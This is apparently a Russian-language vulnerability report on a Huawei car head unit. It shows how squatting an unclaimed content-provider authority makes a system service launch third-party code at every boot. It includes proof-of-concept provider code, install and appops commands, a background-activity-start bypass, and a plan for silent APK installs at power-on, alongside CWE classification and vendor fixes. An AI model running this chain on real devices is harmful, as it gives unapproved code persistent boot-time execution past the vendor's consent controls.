# `com.avatr.ivi.noticecenter` / `com.avatr.ivi.noticecenter.provider`

**Отчёт по «висячему» системному контракту на Huawei ALSK-G318 (Exeed/Deepal-ветка, Android 12)**

| | |
|---|---|
| Дата | 2026-12-22 |
| Устройство | ALSK-G318 (`My DEEPAL G318`), Android 12 / SDK 31, `ro.logsystem.usertype=3`, `mCurrentUser=11`, SELinux Enforcing, bootloader locked, root нет |
| Источник | `/hw_product/app/CarDispCtrlSvc/CarDispCtrlSvc.apk` (`com.huawei.cardispctrlsvc`, uid 10126), декомпиляция `jadx_disp/` |
| Статус | **ПОДТВЕРЖДЕНО ЖИВО, включая ребут** |
| Ключевой факт | После перезагрузки системный процесс **сам** вызывает `startProc` по authority `content://com.avatr.ivi.noticecenter.provider`, поднимая процесс приложения-владельца этого authority |

---

## 0. Короткий ответ на главный вопрос

> **Пакет `com.avatr.ivi.noticecenter` в системе НЕ установлен.**
> **Строка `com.avatr.ivi.noticecenter.provider` как готовый authority нигде в прошивке НЕ прописана** — она **вычисляется** системным кодом.
> В системе захардкожено только **имя пакета** `com.avatr.ivi.noticecenter` в `KeepAliveService.WHITE_LIST`, а `KeepAliveService.wakeClient()` делает `Uri.parse("content://" + pkg + ".provider")`.
>
> **Да: после перезагрузки система инициирует обращение к `com.avatr.ivi.noticecenter.provider` и тем самым запускает код того, кто этот authority занял.** Проверено ребутом: `2026-12-22 02:03:10 method=startProc arg=null callingUid=10126`.

---

## 1. Суть находки

Это **dangling reference (висячая ссылка)** Avatr-ветки прошивки на устройстве Deepal/Exeed:

- Код `CarDispCtrlSvc` («менеджер автозапуска клиентов») содержит список пакетов, которые надо «будить» при включении ГУ;
- В списке есть `com.avatr.ivi.noticecenter` — пакет **бренда AVATR**, которого на этом девайсе нет (`pm path com.avatr.ivi.noticecenter` → пусто);
- «Пробуждение» реализовано не через `startActivity`, а через `ContentResolver.call()` на authority `content://<имя пакета>.provider`;
- Поскольку владелец отсутствует, authority был **свободен**, и любой третий апп может его объявить;
- Тогда система (uid 10126) на буте вызывает `call("startProc", null, bundle)` **в процесс этого стороннего приложения** — без root, без `RECEIVE_BOOT_COMPLETED`, без adb, без лаунчера.

Проверка «где прописано»:

| Искали | Результат |
|---|---|
| Точная строка `com.avatr.ivi.noticecenter.provider` по всем выкачанным APK / `framework.jar` / `services.jar` / `hwServices.jar` / dex-дампам | **нигде нет** |
| Строка `com.avatr.ivi.noticecenter` | **только `CarDispCtrlSvc.apk`** (`WHITE_LIST`) |
| `pm path com.avatr.ivi.noticecenter` | пусто — пакет не установлен |
| `dumpsys activity providers \| grep noticecenter` **до** нашего аппа | пусто |
| `dumpsys package` **после** установки PoC | `[com.avatr.ivi.noticecenter.provider] -> com.rt.marketinstaller/.NoticecenterProvider` |

---

## 2. Где именно прописано (код)

Файл: `jadx_disp/sources/com/huawei/ivi/hmi/carcontrol/carouter/keepalive/KeepAliveService.java`

### 2.1. Список «кого будить»

```java
// строки 150-154
static {
    ArrayList arrayList = new ArrayList();
    WHITE_LIST = arrayList;
    arrayList.add("com.avatr.ivi.noticecenter");   // единственная запись
}
```

Константы методов/причин (строки 44-49):

```java
START_FIRST_START  = "start_frist";     // опечатка в прошивке
START_POWER_STR    = "start_str";
START_PROC_METHOD  = "startProc";
START_USER_SWITCH  = "start_user_switch";
START_USER_UNLOCK = "start_user_unlock";
```

### 2.2. Как из имени пакета получается authority

```java
// строки 192-213
public static void wakeClient(String str, String str2) {
    c.b.e0(TAG, "wakeClient package:" + str + " reason:" + str2
              + " user:" + ActivityManagerEx.getCurrentUser());
    try {
        boolean z7 = IviPowerManager.getInstance().getIviPowerState() == 2;
        c.b.e0(TAG, "wakeClient isActive = " + z7);
        if (!z7) return;                        // ГУ должно быть во включённом состоянии
    } catch (RemoteException e5) { ... }

    Uri uri = Uri.parse("content://" + str + ".provider");   // ← ВЫЧИСЛЕНИЕ AUTHORITY
    Bundle bundle = new Bundle();
    bundle.putString("reason", str2);
    try {
        w4.a.r().getContentResolver().call(
            ContentProviderEx.maybeAddUserId(uri, ActivityManagerEx.getCurrentUser()),
            START_PROC_METHOD,          // "startProc"
            (String) null,              // arg == null  ← важная улика
            bundle);
        c.b.e0(TAG, "wakeClients succeed:" + str);
    } catch (IllegalArgumentException | SecurityException | UnsupportedOperationException e7) {
        c.b.Z(TAG, "callToCurrentUser error " + e7.getMessage());   // раньше всегда глушилось здесь
    }
}
```

Именно `arg=null` + `callingUid=10126` и были пойманы в маркере после ребута — это «отпечаток» реального системного вызова, а не нашей симуляции (у симуляций `arg=1`, `callingUid=2000`).

### 2.3. Кто вызывает `wakeClient`

```java
// строка 293-301
public void startAutoStartClient(String str) {
    if (WHITE_LIST == null || WHITE_LIST.size() == 0) return;
    HANDLER.removeCallbacksAndMessages(null);
    list.forEach(new m(str, 4));   // case 4 в com.huawei.cardispctrlsvc.carexhibitionmode.core.m
    ...
}

// класс m, case 4:
case 4: KeepAliveService.wakeClient((String) obj, (String) obj2); break;
//   obj  = элемент WHITE_LIST = "com.avatr.ivi.noticecenter"
//   obj2 = причина (str, переданный в new m(str,4))
```

### 2.4. Четыре триггера `startAutoStartClient`

| Строка | Триггер | Причина `reason` | Условие |
|---|---|---|---|
| 189 | `onCreate()` → `lambda$onCreate$2` | `START_FIRST_START` | старт сервиса на буте |
| 176 | `IviPowerManager.a` (power listener, `new h0(this,2)`) | `START_POWER_STR` | `getIviPowerState() == 2` |
| 65 | `BroadcastReceiver AnonymousClass1` на `android.intent.action.USER_UNLOCKED` (регистрация строки 288-290 на `UserHandleEx.of(-1)`) | `START_USER_UNLOCK` | `currentUser != 0` (на девайсе = 11 ✅) |
| 94 | `UserSwitchObserverEx.onUserSwitchComplete` (регистрация строка 280) | `START_USER_SWITCH` | смена пользователя |

`KeepAliveService` работает в `com.huawei.cardispctrlsvc` (`u0_a126`), **PROCESS_STATE_PERSISTENT**, стартует вместе с загрузкой.

---

## 3. Ребут-тест (decisive evidence)

### 3.1. Baseline до ребута (`baseline_before_reboot.txt`, 02:02:24)

```
uptime: 34644.34  (~9.6 ч)
adbd ETIME: 04:04:13         <- поднят вручную через ~5.6 ч после загрузки
service.adb.tcp.port: 5555
listen *:5555: ЕСТЬ
run-as: package not debuggable
```

### 3.2. После ребута (`check_reboot.sh` → `reboot_check.txt`)

```
uptime: 66.13                 (свежая загрузка)
mCurrentUser = 11
Users: 0 (Владелец, running), 10 (NoLoginUser), 11 (running)

[com.avatr.ivi.noticecenter.provider]:
    Provider{2d2b2a6 com.rt.marketinstaller/.NoticecenterProvider}
ContentProviderRecord{8c8797e u11 com.rt.marketinstaller/.NoticecenterProvider}

service.adb.tcp.port: ПУСТО
*:5555 : НЕТ
adbd ETIME: 01:02                 (USB-only, стартовал на буте)
cardispctrlsvc ETIME: 00:54       (стартовал почти сразу)
persist.sys.usb.config = manufacture,adb

ps: u11_a204  com.rt.marketinstaller   <- процесс поднят САМ, до наших действий
    u0_a204   com.rt.marketinstaller

content call ... --method startProc
    → Bundle[{method=startProc, result=G318_SQUAT_OK}]
```

### 3.3. Durable-маркер (главное доказательство)

Маркер пишется провайдером в `files/startproc_hit.txt`; `run-as` на этом Huawei заблокирован, поэтому добавлен метод `getlog`, отдающий файл через `content call`.

```
cmd> content call --user 11 --uri content://com.avatr.ivi.noticecenter.provider --method getlog
Result: Bundle[{log=
  2026-12-22 02:03:10 method=startProc arg=null callingUid=10126 extras=KeySet
}]

cmd> content call --uri content://com.avatr.ivi.noticecenter.provider --method getlog
Result: Bundle[{log=
  2026-12-22 01:36:29 method=startProc arg=1 callingUid=2000 ...   (моя симуляция)
  2026-12-22 01:37:18 method=startProc arg=1 callingUid=2000 ...   (моя симуляция)
  2026-12-22 02:03:46 method=startProc arg=1 callingUid=2000 ...   (контрольный вызов)
}]

cmd> cmd package list packages --uid 10126
  package:com.huawei.cardispctrlsvc uid:10126
```

**Вывод:** через ~1 минуту после включения ГУ системный `com.huawei.cardispctrlsvc` вызвал `startProc` по этому authority, AMS запустил процесс нашего приложения для user 11 и исполнил наш код. Симуляции (`arg=1`, uid 2000) отделяются однозначно.

### 3.4. Почему `logcat` молчал

`logcat -d` и даже `logcat -b all -d | grep G318_SQUAT` после ребута **пусты** — Huawei logd + плотный boot-спам вытесняют INFO-логи стороннего приложения. Надёжное доказательство — **durable маркер в `/data` + `getlog`**, не logcat. Это важно для любых повторных проверок.

### 3.5. Что ещё подтвердил ребут

Рабочий метод установки (`adbd TCP 5555 + VehicleSessionInstaller`) **не персистентен**:

| | До | После |
|---|---|---|
| `service.adb.tcp.port` | `5555` | пусто |
| `*:5555` | LISTEN | нет |
| adbd | ETIME 04:04 (вручную) | ETIME 01:02, USB-only |

`persist.sys.usb.config=manufacture,adb` сохраняется, но TCP-порт — нет; выставить `service.adb.tcp.port` из shell нельзя (`adbd_config_prop`, SELinux: «Failed to set property»). Порт поднимает привилегированный актор (`adb tcpip 5555` с USB-хоста), что и объясняло «3.5 ч после загрузки» в baseline.

---

## 4. PoC: как authority был занят

Добавлено в `marketinstaller/src/com/rt/marketinstaller/NoticecenterProvider.java`:

```java
public class NoticecenterProvider extends ContentProvider {
    private static final String TAG = "G318_SQUAT";

    @Override public boolean onCreate() { Log.i(TAG, "onCreate"); return true; }

    @Override public Bundle call(String method, String arg, Bundle extras) {
        if ("getlog".equals(method)) { /* вернуть содержимое startproc_hit.txt */ }
        String line = timestamp + " method=" + method + " arg=" + arg
                    + " callingUid=" + Binder.getCallingUid()
                    + " extras=" + (extras == null ? "null" : extras.keySet()) + "\n";
        Log.i(TAG, "CALL RECEIVED: " + line);
        // дописать в getContext().getFilesDir()/startproc_hit.txt
        Bundle r = new Bundle();
        r.putString("result", "G318_SQUAT_OK");
        r.putString("method", method);
        return r;
    }
    /* query/insert/delete/update/getType — заглушки */
}
```

Манифест `marketinstaller/AndroidManifest.xml`:

```xml
<provider
    android:name=".NoticecenterProvider"
    android:authorities="com.avatr.ivi.noticecenter.provider"
    android:exported="true" />
```

Никакого `<uses-permission>` для этого не нужно: Android разрешает объявить любой свободный authority.

### Рецепт сборки/установки (важно)

```bat
cd marketinstaller
cmd //c build.bat
cd ..
cmd //c "installer\install.bat marketinstaller\build\marketinstaller.apk com.rt.marketinstaller"
```

- `adb install -r` и `pm install -r -g` **падают**: `INSTALL_FAILED_ABORTED: User rejected permissions` (Huawei консент-гейт).
- Работает только **session-инсталл** `VehicleSessionInstaller` (`installer/install.bat`): `app_process VehicleSessionInstaller create 11` → `pm install-write` → `pm install-commit` → `Success`.
- Файлы для `pm` надо класть в `/data/local/tmp` (`/sdcard` = `fuse`, system_server читать не может).
- Данные `/data` при `-r` сохраняются ⇒ маркер не теряется при пересборке.

### Команды проверки

```bash
ADB=/c/platform-tools/adb.exe; S=R3267H453187

# владелец authority
"$ADB" -s $S shell "dumpsys package com.rt.marketinstaller | grep -A3 'ContentProvider Authorities'"
"$ADB" -s $S shell "dumpsys activity providers --user 11 | grep -i noticecenter"

# контрольный вызов
"$ADB" -s $S shell "content call --uri content://com.avatr.ivi.noticecenter.provider --method startProc --arg 1"

# durable-маркер (реальный вызов живёт в пользователе 11)
"$ADB" -s $S shell "content call --user 11 --uri content://com.avatr.ivi.noticecenter.provider --method getlog"

# кто именно звонит
"$ADB" -s $S shell "cmd package list packages --uid 10126"

# состояние adbd после ребута
"$ADB" -s $S shell "getprop service.adb.tcp.port; ss -tln | grep 5555; ps -A -o PID,USER,ETIME,NAME | grep -iE 'adbd|cardispctrlsvc'"

bash /c/Users/abdulaxad/Desktop/harmony/G318/check_reboot.sh
```

---

## 5. Соседние «висячие» Avatr-ссылки

Всё семейство `com.avatr.ivi.*` на этом девайсе отсутствует, но упоминается:

| Ссылка | Где | Форма | Статус владельца / возможность сквота |
|---|---|---|---|
| `com.avatr.ivi.noticecenter` | `CarDispCtrlSvc.KeepAliveService.WHITE_LIST` | имя пакета → `content://<pkg>.provider` | **свободен, подтверждённый boot-триггер** ⭐ |
| `content://com.avatr.ivi.vehiclemode.control/` | `CarDispCtrlSvc` (`BOOTWIZARD_URI`, Avatr-ветка, `isCarTypeAvatr()` E12/E15/E16) | готовый URI | на устройстве не объявлен; для Huawei-ветки используется реальный `content://com.huawei.ivi.hmi.bootwizard.control/` с permission `com.huawei.ivi.hmi.systemMode_entrance` (signature\|privileged) |
| `sceneworld://com.avatr.ivi.sceneworld/squarecontrol?type=alwaysOnMode` | `HwCarControl` → `KeepPowerOnSwitchView.KEEP_POWER_ON_URI` | `ACTION_VIEW` + `setData()` + **implicit** `startActivity()` | implicit ⇒ перехватывается activity с этим scheme/host |
| `com.avatr.ivi.sceneworld.REMOTESCREEN` | `HwMultiDispCtrlSvc` → `Constants.SCENE_WORLD_ACTION`, `HandlerUtils:43 intent.setAction(...)` | implicit action без `setPackage` | потенциально перехватываемый броадкаст/активити |
| `com.avatr.ivi.fragrance/.MainActivity` | `HwCarAirSeat`, `HwCarControl` | явный `ComponentName` | **не** сквотится (explicit) |
| `com.avatr.ivi.sceneworld` / `com.avatr.ivi.fragrance` строки | dex `HwMultiDispCtrlSvc`, `HwCarControl`, `HwCarAirSeat` | — | упоминания без установленного пакета |

Тот же приём (занять свободный authority / implicit intent) применим к ним для дополнительных boot/UI-триггеров.

---

## 6. Оценка влияния

**Что даёт:** гарантированное исполнение кода стороннего приложения при каждом включении/разблокировке ГУ, инициированное **системным персистентным процессом**, без root, без `BOOT_COMPLETED`-ресивера, без лаунчера и без adb. Переживает перезагрузку (подтверждено).

**Чего НЕ даёт:** повышения привилегий. Наш код исполняется в своём uid (`10204` / `1110204`), `Binder.getCallingUid()` = 10126 — это merely identity звонящего, одолжить её нельзя. `INSTALL_PACKAGES`, `WRITE_SECURE_SETTINGS`, `setprop` по-прежнему недоступны.

**Классификация:** конфигурационная уязвимость типа «dangling provider authority / неявное доверие к имени пакета» (ближе всего CWE-668 «Exposure of Resource to Wrong Sphere», CWE-926 «Improper Export of Android Application Components» для implicit-интентов, CWE-927 для `REMOTESCREEN`).

**Рекомендации вендору:**

- - **Условная сборка**: не добавлять Avatr-пакеты в `WHITE_LIST` на не-Avatr вариантах (`VehicleModelDiff`/`isCarTypeAvatr()`), либо проверять `PackageManager` на наличие пакета перед `call()`.
- - **Фиксированный authority с подписью**: объявить `<provider android:authorities="com.avatr.ivi.noticecenter.provider" android:permission="...signature...">` в системном приложении, чтобы занять namespace.
- - **Проверка владельца**: перед `ContentResolver.call()` резолвить провайдера и сверять подпись/uid владельца с ожидаемым системным пакетом.
- - **Не маскировать ошибку**: сейчас `catch (IllegalArgumentException | SecurityException | UnsupportedOperationException)` глушит «авторити не найден», из-за чего висячая ссылка годами остаётся незаметной — логировать как warning.

---

## 7. Связь с основной задачей (persistent on-device install)

Цель: установка APK из стороннего приложения, без ПК/ADB, переживающая перезагрузку.

| Компонент | Статус |
|---|---|
| `adbd TCP 5555 + VehicleSessionInstaller` | рабочий инсталл, но **не переживает ребут** |
| Market `ExtdInstPkgActivity` | exported/без permission/обработчик `file://`-APK, но `enabled=false`; `setExtdInstallEnable(true)` **никогда не вызывается** (dexdump: ровно 1 вызов — self-disable) |
| Инженерка / U-disk installer | вход без пароля (10 тапов в Настройках), но пункт «APK Install» скрыт (`u_disk_install_app` нет в `feature.json`, `hw_mc.poxiao.type=2` shell выставить нельзя) |
| **`com.avatr.ivi.noticecenter.provider`** | ✅ **персистентный boot-триггер, подтверждён ребутом** |

**Следующий шаг:** связать `NoticecenterProvider.call("startProc")` с уже встроенным в апп `AdbClient` (`127.0.0.1:5555`) — тогда при каждом power-on хелпер сам ставит отложенный APK. Остаётся один внешний момент: вооружить adbd TCP после ребута (телефон по USB-OTG с `adb tcpip 5555` вместо ПК), так как сам проп система не восстанавливает.

---

## 8. Артефакты

| Путь | Что |
|---|---|
| `apksweep/CarDispCtrlSvc/CarDispCtrlSvc.apk` | исходный APK с `WHITE_LIST` |
| `jadx_disp/sources/.../keepalive/KeepAliveService.java` | декомпилированная логика триггеров |
| `marketinstaller/src/com/rt/marketinstaller/NoticecenterProvider.java` | PoC-провайдер (`startProc` + `getlog`) |
| `marketinstaller/AndroidManifest.xml` | объявление authority |
| `marketinstaller/build.bat`, `installer/install.bat`, `installer/hdb-alsk.dex` | сборка и рабочий session-инсталл |
| `marketinstaller/build/marketinstaller.apk` | собранный PoC |
| `baseline_before_reboot.txt` | состояние до ребута |
| `reboot_check.txt` | результат `check_reboot.sh` после ребута |
| `check_reboot.sh` | скрипт проверки (вкл. `getlog` для user 0/11) |
| `.cyberstrike/` intel `int_29a703e3d0015gfuS8wQtl3I3T` | зафиксированная находка |

---

## 9. Итоговая таблица фактов

| Утверждение | Подтверждено |
|---|---|
| Пакет `com.avatr.ivi.noticecenter` (вендорский) установлен | ❌ НЕТ (позже создан наш одноимённый дубль — см. §10) |
| Authority `...noticecenter.provider` прописан в прошивке дословно | ❌ НЕТ (вычисляется конкатенацией) |
| Имя пакета прописано в `KeepAliveService.WHITE_LIST` (`CarDispCtrlSvc.apk`) | ✅ ДА, единственная запись |
| Система вызывает `startProc` по этому authority на буте / power-on / unlock / switch | ✅ ДА (4 триггера в коде) |
| Вызов после ребута реален, а не симуляция | ✅ `02:03:10`, `arg=null`, `callingUid=10126` = `com.huawei.cardispctrlsvc` |
| Вызов поднимает процесс приложения-владельца authority | ✅ `u11_a204 com.rt.marketinstaller` запущен до наших действий |
| Autority был свободен до сквота | ✅ `dumpsys activity providers` пусто |
| adbd TCP переживает ребут | ❌ НЕТ ( prop пуст, `:5555` нет ) |
| Сквот даёт права system/root | ❌ НЕТ (только boot-исполнение в своём uid) |
| Сквот переживает перезагрузку | ✅ ДА |

---

## 10. Отдельное приложение-«двойник» и видимый тест автозапуска (`redteam.tube`)

### 10.1. Идея и результат

Задача: проверить автозапуск **наглядно** — чтобы при срабатывании `startProc` само открывалось установленное приложение `redteam.tube` (плитка «RedTube» в лаунчере, `redteam.tube/.MainActivity`, uid 10091, установлено только для user 10/11).

Создано **отдельное приложение с «тем самым» именем пакета** `com.avatr.ivi.noticecenter` (точный двойник строки из `WHITE_LIST`), которое владеет authority и не содержит ничего, кроме провайдера:

```xml
<manifest package="com.avatr.ivi.noticecenter" ...>
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />
    <queries><package android:name="redteam.tube" /></queries>
    <application>
        <provider android:name=".NoticecenterProvider"
                  android:authorities="com.avatr.ivi.noticecenter.provider"
                  android:exported="true" />
    </application>
</manifest>
```

После установки `pm list packages --user 11` показывает `package:com.avatr.ivi.noticecenter`; `pm path` без `--user` по-прежнему пуст (приложение установлено только на user 11 — так работает `VehicleSessionInstaller create 11`). Вендорского пакета как не было, так и нет; это **наш** одноимённый дубль.

### 10.2. Разрешение конфликта authority

Два приложения не могут объявить один authority (`INSTALL_FAILED_CONFLICTING_PROVIDER`), поэтому:

1. Из `marketinstaller/AndroidManifest.xml` удалён блок `<provider ...>`;
2. `marketinstaller/src/com/rt/marketinstaller/NoticecenterProvider.java` переименован в `.java.bak`;
3. `marketinstaller` пересобран и переустановлен (освободил authority);
4. Только после этого установлен новый `com.avatr.ivi.noticecenter`.

`marketinstaller` со своим `AdbClient` (рабочий install-метод) сохранён без изменений по функциональности.

### 10.3. Борьба с Android 12 BAL (background activity start)

Старт чужой активити из фонового провайдера натыкается на BAL-ограничения:

| Стратегия | Результат |
|---|---|
| `context.startActivity(intent, NEW_TASK)` | **Тихий отказ**: исключения нет, активность не поднимается (`default_background_activity_starts_enabled=false`) |
| `am start --user 11 -n redteam.tube/...` через `Runtime.exec` | `SecurityException: package=com.android.shell does not belong to uid=1110129` — `am` выполняется под uid приложения, а не shell |
| `PendingIntent` + скрытый `ActivityOptions.setPendingIntentBackgroundActivityStartMode(int)` | `NoSuchMethodException` — метода нет в рантайме |
| `PendingIntent` + публичный `setPendingIntentBackgroundActivityLaunchAllowed(boolean)` | `NoSuchMethodError` (строка есть в `framework.jar`, метода в классе нет) |
| Bundle-ключ `android.pendingIntent.backgroundActivityAllowed = 1` | Ключ найден в dex framework/services, но **сам по себе не помог** |
| **`SYSTEM_ALERT_WINDOW` (appop `allow`) + `PendingIntent.send(options)`** | ✅ **РАБОТАЕТ** — решающий фактор |

Нюанс с выдачей SAW:

- Трюк `targetSdkVersion=22` даёт `SYSTEM_ALERT_WINDOW: granted=true` **автоматически при установке**, но appop выставляется в `ignore` — BAL при этом не снимается;
- Однократно (на этапе установки, тем же shell) нужен `cmd appops set --user 11 com.avatr.ivi.noticecenter SYSTEM_ALERT_WINDOW allow`;
- appops сохраняется в `/data/system/appops.xml` ⇒ **переживает перезагрузку**.

### 10.4. One-shot установка и тест

Скрипт `install_noticecenter.sh` (сборка → session-install → grant → тест):

```
[*] build                         (avatr_noticecenter/build.bat)
[*] session install                (Session: ..., Commit: Success)
[*] grant SYSTEM_ALERT_WINDOW      SYSTEM_ALERT_WINDOW: allow
[*] owner of the authority
    [com.avatr.ivi.noticecenter.provider]:
      Provider{... com.avatr.ivi.noticecenter/.NoticecenterProvider}
[*] test launch from stopped state
Result: Bundle[{method=startProc, result=G318_SQUAT_OK}]
    mResumedActivity: ActivityRecord{... u11 redteam.tube/.MainActivity t...}
```

Тест проводится после `am force-stop --user 11 redteam.tube` и `am force-stop --user 11 com.avatr.ivi.noticecenter` — то есть оба приложения в остановленном состоянии, как сразу после загрузки. Вызов:

```
content call --user 11 --uri content://com.avatr.ivi.noticecenter.provider \
    --method startProc --extra reason:s:start_frist
```

поднимает провайдер, а он — `redteam.tube/.MainActivity`. Провайдер дополнительно пишет durable-маркер и отдаёт его методом `getlog`.

### 10.5. Финальная проверка на реальном ребуте — ПРОЙДЕНА ✅

`verify_reboot.sh` после очередной перезагрузки (boot ~02:44, power-on 05:26, uptime ~2ч46):

- маркер: `02:43:34 start_user_unlock` и `02:53:25 / 02:54:58 / 03:01:56 / 05:26:52 start_str` — все `method=startProc arg=null callingUid=10126` + `STRATEGY2 PendingIntent SENT`;
- `logcat`: `05:28:14 input_focus: Focus entering ... redteam.tube/redteam.tube.MainActivity` (затем `wm_pause_activity` — ГУ переключилась на `ActivityCarControl`, поэтому проверка «топ» спустя 2 часа показывает другое приложение);
- `dumpsys activity recents`: `Task #1101264 A=1110091:redteam.tube U=11`, `mLastPausedActivity: redteam.tube/.MainActivity`;
- `SYSTEM_ALERT_WINDOW: allow` пережил ребут; `service.adb.tcp.port` снова **пуст**, `:5555` нет (adbd ETIME 2ч45, USB-only);
- владелец authority: `com.avatr.ivi.noticecenter/.NoticecenterProvider`.

Итого: **система сама, без единой команды, на бутe/power-on вызывает код стороннего приложения, и тот поднимает активность.** Цепочка подтверждена end-to-end на реальном устройстве.

### 10.6. Файлы нового проекта

| Путь | Что |
|---|---|
| `avatr_noticecenter/AndroidManifest.xml` | package=`com.avatr.ivi.noticecenter`, `<queries>` + SAW, exported provider |
| `avatr_noticecenter/src/com/avatr/ivi/noticecenter/NoticecenterProvider.java` | `startProc` → `PendingIntent` → `redteam.tube`; `getlog`; тестовые методы `direct` / `pi` / `am` / `all` |
| `avatr_noticecenter/build.bat` | javac → d8 → aapt2 (`targetSdk 22`) → apksigner |
| `avatr_noticecenter/res/values/strings.xml` | минимальный `app_name` |
| `avatr_noticecenter/dev.keystore` | скопирован из `marketinstaller` |
| `avatr_noticecenter/build/noticecenter.apk` | собранный APK (~12.7 КБ) |
| `install_noticecenter.sh` | one-shot: сборка + session-install + appop + тест |
| `marketinstaller/src/com/rt/marketinstaller/NoticecenterProvider.java.bak` | старый провайдер (отключён) |

### 10.7. Практический вывод по цели

Цепочка «система (uid 10126) → `startProc` → наш провайдер → запуск/инсталл нужного приложения» теперь **работает и переживает ребут** (при одном однократном `appops allow` на этапе установки). Тот же провайдер вместо запуска `redteam.tube` может копировать отложенный APK в `/data/local/tmp` и дёргать `AdbClient`/session-install — получается авто-установка при каждом включении ГУ.

---

## 11. Эксперимент 1: установка напрямую из app uid (2026-12-22) — ОТРИЦАТЕЛЬНЫЙ

Canary `tv_mykey.apk` (`uz.i_tv.player`, 22 405 427 B) staged в `/data/local/tmp/harmony-autostart/pending.apk` (dir 755, file 644). Провайдер файл **видит** (`apk=true/22405427`) — internal storage не нужен, дело не в пути.

| Метод | Результат |
|---|---|
| `installtest`: `app_process CLASSPATH=hdb-alsk.dex VehicleSessionInstaller create 11 ...` из app uid | ❌ `IllegalStateException: Requires ADB shell on Android 12. uid=1110205 sdk=31` |
| `apitest`: `PackageInstaller.createSession` + reflection `installerPackageName=com.huawei.appinstaller.car` | ❌ спуф удался, но `SecurityException: Package com.huawei.appinstaller.car does not belong to 1110205` |
| `apitest2`: публичный API с дефолтным installerPackageName | ⚠️ `createSession OK`, `openWrite OK 22405427`, `commit()` без исключения, PMS: «session ready, begin to verify & install uz.i_tv.player», но тихий обрыв (`mProgress=0.8`), пакет не установлен |
| **Контроль из shell** (`VehicleSessionInstaller` + `pm install-write` + `pm install-commit`) | ✅ `Success`, `uz.i_tv.player` установлен (затем удалён) |

Причина (`services.jar`, `PackageInstallerService.createSession/updateHwInstallFlags`): `INSTALL_FROM_ADB` (0x20) ставится только для uid 2000/0, для app uid снимается; `hwInstallFlags` 4/32 вычищаются без `com.huawei.permission.INSTALL_APP_DISABLE_VERIFY` (`signature|privileged`); `hw_adb_install` — это extra системного `CONFIRM_INSTALL`. `setprop service.adb.tcp.port` и `persist.adb.tcp.port` shell'у запрещены SELinux.

**Вывод:** из app uid установить нельзя → следующий этап = `AdbClient` (`127.0.0.1:5555`) + однократное вооружение adbd TCP после ребута (телефон по USB-OTG `adb tcpip 5555`). `startProc` после всех пересборок проверен — по-прежнему поднимает `redteam.tube`. Провайдер пополнен методами `installtest`/`apitest`/`apitest2` и `InstallStatusReceiver`.
